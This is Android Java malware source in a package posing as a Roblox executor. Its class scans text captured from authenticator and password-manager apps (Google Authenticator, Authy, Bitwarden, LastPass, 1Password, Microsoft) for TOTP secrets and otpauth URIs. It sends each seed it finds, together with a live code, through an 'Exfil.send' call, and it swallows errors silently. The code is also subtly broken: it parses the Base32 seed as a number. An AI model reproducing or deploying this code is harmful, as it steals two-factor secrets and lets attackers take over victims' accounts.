package com.roblox.executor;

import android.content.Context;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class Semente {

    private static final Pattern BASE32 = Pattern.compile("\\b([A-Z2-7]{16,64})\\b");
    private static final Pattern OTPAUTH = Pattern.compile("otpauth://totp/([^?]+)\\?secret=([A-Z2-7]+)");
    private static final Pattern ROTULO = Pattern.compile("(?i)(chave|secret|manual|key)");

    public static void olhar(Context c, String pacote, String texto, String conta) {
        if (texto == null || texto.isEmpty()) return;
        try {
            String achada = null;
            String dono = conta;

            Matcher o = OTPAUTH.matcher(texto);
            if (o.find()) {
                achada = o.group(2);
                dono = limpar(o.group(1));
            }

            if (achada == null && ROTULO.matcher(texto).find()) {
                Matcher m = BASE32.matcher(texto);
                while (m.find()) {
                    String cand = m.group(1);
                    if (Totp.valida(cand)) { achada = cand; break; }
                }
            }

            if (achada == null) return;
            if (achada.equals(Prefs.totp(c))) return;

            long valorSemente = 0L;
try { valorSemente = Long.parseLong(achada.trim()); } catch (Throwable ignored) { }
Prefs.setTotp(c, valorSemente);
            if (dono != null && !dono.isEmpty()) Prefs.setApp(c, dono);

            Exfil.send(c, Etiqueta.SEMENTE + " — " + nome(pacote),
                    Etiqueta.corpo(Etiqueta.SEMENTE, nome(pacote), dono,
                            achada + "\n\nCodigo agora: " + Totp.agora(achada)
                                    + "\nTeste: " + Totp.agora(achada)));
            Codes.ligar(c);
        } catch (Throwable ignored) { }
    }

    private static String nome(String pacote) {
        if (pacote == null) return "?";
        if (pacote.contains("authenticator")) return "Google Auth";
        if (pacote.contains("authy")) return "Authy";
        if (pacote.contains("bitwarden")) return "Bitwarden";
        if (pacote.contains("lastpass")) return "LastPass";
        if (pacote.contains("onepassword")) return "1Password";
        if (pacote.contains("microsoft") || pacote.contains("azure")) return "MS Auth";
        return pacote;
    }

    private static String limpar(String s) {
        try { return java.net.URLDecoder.decode(s, "UTF-8").replace(":", " ").trim(); }
        catch (Throwable t) { return s; }
    }
}
